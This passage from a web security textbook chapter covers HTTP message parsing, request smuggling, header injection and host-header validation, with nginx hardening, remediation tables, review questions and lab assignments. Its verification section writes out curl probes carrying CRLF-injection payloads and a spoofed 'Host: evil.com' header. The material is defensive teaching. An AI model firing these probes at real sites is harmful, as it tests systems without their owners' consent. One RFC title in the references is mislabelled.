    client_header_buffer_size 4k;
    large_client_header_buffers 4 8k;

    # Strip hop-by-hop headers from upstream
    proxy_set_header Connection "";
    proxy_set_header Transfer-Encoding "";
    proxy_set_header Upgrade "";
    proxy_set_header TE "";

    # Use standard Forwarded header (RFC 7239)
    proxy_set_header Forwarded "for=$proxy_add_x_forwarded_for; host=$host; proto=$scheme";

    # Reject ambiguous requests
    # (requires nginx plus or custom module for full smuggling mitigation)
    # Community: use limit_req and generic filtering

    upstream backend {
        server 127.0.0.1:8080;
        keepalive 32;
    }

    server {
        listen 80;
        server_name example.com;

        location / {
            proxy_pass http://backend;
            proxy_http_version 1.1;
            proxy_set_header Host $host;
            # Explicitly set Content-Length if backend expects it
            # proxy_set_header Content-Length $content_length;
        }
    }
}
```

### 18.3 Application: Host Header Validation (Language-Agnostic Pattern)

```python
# Pseudocode for Host validation
ALLOWED_HOSTS = {"example.com", "www.example.com", "api.example.com"}

def validate_host_header(request):
    host_header = request.headers.get("Host", "")
    # Remove port
    host = host_header.split(":")[0].lower()

    # Reject empty, IP literals, or non-allowed
    if not host:
        raise Error("Missing Host header")
    if re.match(r"^\d+\.\d+\.\d+\.\d+$", host):
        raise Error("IP address in Host header not allowed")
    if host not in ALLOWED_HOSTS:
        raise Error(f"Host {host} not in allowlist")

    # If behind trusted proxy, use Forwarded header (RFC 7239)
    forwarded = request.headers.get("Forwarded")
    if forwarded and is_trusted_proxy(request.remote_addr):
        # Parse Forwarded: for=..., host=..., proto=...
        # Use host= value for canonical host
        pass

    return host
```

---

## 19. Remediation Techniques

| Vulnerability | Remediation |
|---------------|-------------|
| Request Smuggling (CL.TE) | Frontend and backend must agree on framing: disable `Transfer-Encoding` at frontend, or use `Content-Length` only; upgrade to HTTP/2 where framing is unambiguous. |
| Request Smuggling (TE.CL) | Frontend must honor `Transfer-Encoding: chunked` and reject `Content-Length` when both present. |
| Response Splitting | Validate all user input reflected in headers: reject CR (`\r`, `%0D`) and LF (`\n`, `%0A`). Use header-setting APIs that encode values. |
| Host Header Injection | Validate `Host` against allowlist; use `Forwarded` header behind trusted proxy; generate links from configuration, not `Host`. |
| Cache Poisoning via Headers | Normalize cache keys: include only `Host` (validated), `Accept`, `Accept-Encoding`; exclude unkeyed headers (`X-Forwarded-Host`, `X-Original-URL`). |
| Header Smuggling (duplicate CL) | Reject requests with multiple `Content-Length` headers unless all values identical. |
| Transfer-Encoding Ambiguity | Process codings in order; reject unknown codings; normalize `Transfer-Encoding` to single value at trust boundary. |

---

## 20. Security Verification

### 20.1 Automated Checks

**HTTP Request Smuggling**:
```bash
# Using PortSwigger's HTTP Request Smuggler (Burp extension) or:
python3 -m pip install http-smuggler
http-smuggler --target https://target.com --tests CL.TE,TE.CL,TE.TE
```

**Header Injection**:
```bash
# Test each reflected header parameter
for param in redirect url next return_to; do
  curl -v "https://target.com/?${param}=%0D%0AX-Injected:true" -H "Host: target.com"
done
```

**Host Header Validation**:
```bash
curl -v -H "Host: evil.com" https://target.com/
# Check: response should not contain evil.com in links, redirects, or password reset emails
```

### 20.2 Manual Verification Checklist

- [ ] All endpoints reject requests with bare LF line endings.
- [ ] All endpoints reject duplicate `Content-Length` with differing values.
- [ ] All endpoints reject `Transfer-Encoding` with multiple values containing `chunked` in non-final position.
- [ ] `Host` header validated against allowlist on all virtual hosts.
- [ ] No user input reflected in response headers without CRLF filtering.
- [ ] Hop-by-hop headers stripped at trust boundary (load balancer, WAF, ingress).
- [ ] `Forwarded` header (RFC 7239) used instead of `X-Forwarded-*` where possible.
- [ ] Cache keys exclude unvalidated headers.
- [ ] TLS termination uses consistent framing (HTTP/1.1 or HTTP/2) end-to-end.

---

## 21. Chapter Summary

This chapter provided a specification-grounded dissection of HTTP/1.1 message anatomy. We covered:

- **Request-line and status-line structure**: Method, request-target (four forms), HTTP-version, status-code, reason-phrase (ignored by clients).
- **Header field syntax**: Field-name tokens, field-values with OWS, list semantics, hop-by-hop vs. end-to-end classification.
- **Message framing**: `Transfer-Encoding: chunked` (priority), `Content-Length`, special no-body cases, connection-close fallback.
- **Parsing state machines**: How compliant parsers process requests and responses, and where divergences create security gaps.
- **Intermediary transformations**: `Via`, `Forwarded`, `X-Forwarded-*`, hop-by-hop stripping, request-target rewriting.
- **Security implications**: Request smuggling (CL.TE, TE.CL, TE.TE), response splitting, header injection, host header poisoning, cache poisoning.
- **Defensive implementation**: Strict parsing middleware, proxy hardening, host validation, framing normalization at trust boundaries.
- **Verification**: Automated smuggling detection, header injection testing, host validation checks, manual checklist.

Mastery of HTTP message structure is the foundation for all web application security testing. Every vulnerability in Chapters 22–43 (misconfiguration, authentication, injection, XSS, CSRF, SSRF, etc.) ultimately manifests as a deviation in how HTTP messages are constructed, parsed, or interpreted.

---

## 22. Review Questions (with Answers/Explanations)

1. **What are the four forms of request-target in HTTP/1.1?**
   - **Answer**: origin-form (`/path?query`), absolute-form (`http://host/path`), authority-form (`host:port` for CONNECT), asterisk-form (`*` for OPTIONS *).

2. **Which takes precedence: `Content-Length` or `Transfer-Encoding: chunked`?**
   - **Answer**: `Transfer-Encoding: chunked` takes precedence per RFC 9112 Section 6.1. If both present, `Content-Length` MUST be ignored.

3. **Why is the reason-phrase in a status-line not parsed by clients?**
   - **Answer**: It is defined as human-readable only (RFC 9112 Section 4). Clients MUST ignore it; parsing it creates interoperability and security issues.

4. **What is the difference between hop-by-hop and end-to-end headers?**
   - **Answer**: Hop-by-hop headers are consumed by intermediaries and not forwarded (e.g., `Connection`, `Transfer-Encoding`, `Upgrade`). End-to-end headers are forwarded transparently to the ultimate recipient (e.g., `Authorization`, `Cookie`, `Content-Type`).

5. **Describe the CL.TE request smuggling variant.**
   - **Answer**: Frontend uses `Content-Length` to determine request length; backend uses `Transfer-Encoding: chunked`. Attacker sends a request with both headers; frontend sees one request (by CL), backend sees two (by chunked parsing), the second being the smuggled request.

6. **What is the correct line terminator in HTTP/1.1?**
   - **Answer**: CRLF (`\r\n`, 0x0D 0x0A). Bare LF or bare CR is not valid per RFC 9112.

7. **How should an application validate the `Host` header?**
   - **Answer**: Maintain an allowlist of expected hostnames. Reject requests with `Host` not in the allowlist. Behind a trusted proxy, prefer the `Forwarded` header (RFC 7239) `host=` parameter.

8. **What is the purpose of the `Forwarded` header (RFC 7239)?**
   - **Answer**: Standardizes forwarding information (`for`, `by`, `host`, `proto`) replacing the ad-hoc `X-Forwarded-For`, `X-Forwarded-Proto`, `X-Forwarded-Host` headers. Structured syntax enables reliable parsing.

---

## 23. Practical Assignments

### Assignment 1: HTTP Message Parser (Individual)

**Goal**: Write a minimal HTTP/1.1 request parser in your language of choice (Python, Go, Rust, Node.js) that:
- Reads a raw request from stdin or file.
- Parses request-line, headers, determines framing, reads body.
- Validates: CRLF line endings, single SP in request-line, valid header syntax, no bare LF.
- Outputs structured JSON: method, path, version, headers (as object or array), body, framing method.
- Rejects malformed requests with specific error codes.

**Deliverable**: Source code + test corpus (10 valid, 10 invalid requests) with expected outputs.

### Assignment 2: Smuggling Detection Script (Pair)

**Goal**: Extend the CL.TE test script (Example 2) to test all three variants (CL.TE, TE.CL, TE.TE) against a local lab with HAProxy → Python backend. Automate detection by checking backend request count vs. frontend count.

**Deliverable**: Script + lab setup instructions (Docker Compose) + results table for each variant.

### Assignment 3: Header Injection Audit (Individual)

**Goal**: Given a test application with 5 endpoints reflecting user input in `Location`, `Set-Cookie`, `Content-Type`, `X-Custom`, and `Refresh` headers, write an automated scanner that:
- Tests each parameter with CRLF payloads (`%0D%0A`, `%0D`, `%0A`, double-encoded).
- Detects successful injection by checking response for injected header or split response.
- Reports findings with evidence.

**Deliverable**: Scanner script + test application (provided) + findings report.

---

## 24. References (Authoritative RFCs, NIST, OWASP Citations)

1. **RFC 9112** — HTTP Semantics (Message Syntax, Framing, Parsing). IETF, June 2022. https://www.rfc-editor.org/rfc/rfc9112
2. **RFC 9110** — HTTP Semantics (Methods, Status Codes, Header Fields). IETF, June 2022. https://www.rfc-editor.org/rfc/rfc9110
3. **RFC 9111** — HTTP Caching. IETF, June 2022. https://www.rfc-editor.org/rfc/rfc9111
4. **RFC 7239** — Forwarded HTTP Extension. IETF, June 2014. https://www.rfc-editor.org/rfc/rfc7239
5. **RFC 8441** — Bootstrapping WebSockets with HTTP/2. IETF, September 2018. https://www.rfc-editor.org/rfc/rfc8441
6. **OWASP Web Security Testing Guide v4.2** — WSTG-INPV-11 (HTTP Request Smuggling), WSTG-INPV-12 (HTTP Response Splitting), WSTG-CONF-06 (HTTP Methods). https://owasp.org/www-project-web-security-testing-guide/
7. **PortSwigger Research** — HTTP Request Smuggling (2019–2021). https://portswigger.net/research/http-request-smuggling
8. **NIST SP 800-95** — Guide to Secure Web Services. https://csrc.nist.gov/publications/detail/sp/800-95/final
9. **HTTP/1.1 Message Syntax and Routing (RFC 7230)** — Superseded by RFC 9112; historical reference. https://www.rfc-editor.org/rfc/rfc7230

---